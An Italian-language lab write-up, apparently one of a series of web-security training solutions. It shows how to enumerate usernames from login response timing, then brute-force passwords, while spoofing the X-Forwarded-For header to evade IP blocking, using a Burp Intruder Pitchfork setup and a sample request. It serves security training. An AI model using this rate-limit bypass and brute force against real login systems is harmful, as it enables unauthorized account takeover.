**Italiano** · [English](../en/authentication-session/05-username-enumeration-response-timing.md)

# Lab 05 — Enumerazione username tramite tempi di risposta

> **Modulo:** Authentication & Session (Practitioner) · **Tempo:** 6 min · **Tecnica:** `X-Forwarded-For` + Timing

## Sintesi

1. Il blocco IP legge il primo indirizzo dell'header `X-Forwarded-For`.
2. In Burp Intruder, **Pitchfork** ruota in sequenza l'ultimo ottetto dell'IP per azzerare il limite.
3. Trovato lo username con delay anomalo (ms alti), ripeti **Pitchfork** sulle password.

## Flusso e Intruder

```text
[1. User Enum]   Pitchfork(IP seq, user list) --> delay ms > baseline
[2. Brute-Force] Pitchfork(IP seq, pass list) --> 302 / Length diversa
```

| Fase | Tipo | Set 1 (IP) | Set 2 | Segnale |
| --- | --- | --- | --- | --- |
| 1. User enum | `Pitchfork` | `Numbers` (1-N) | Wordlist user | ms > baseline |
| 2. Pass brute | `Pitchfork` | `Numbers` (1-N) | Wordlist pass | `302` / `Length` |

## Richiesta (sanitizzata)

```http
POST /login HTTP/1.1
Host: <TARGET_IN_SCOPE>
X-Forwarded-For: 192.0.2.§1§
Content-Type: application/x-www-form-urlencoded

username=§user§&password=§pass§
```

## Note rapide

* **Anti-jitter:** conferma il picco in Repeater (3 invii o password lunga).
* **Range IP:** oltre 254 tentativi ruota il 3° ottetto o usa Python stdlib.
* **Target reali:** funziona se il server legge l'IP a sinistra (`split(',')[0]`).

[Torna all'indice](../README.md)
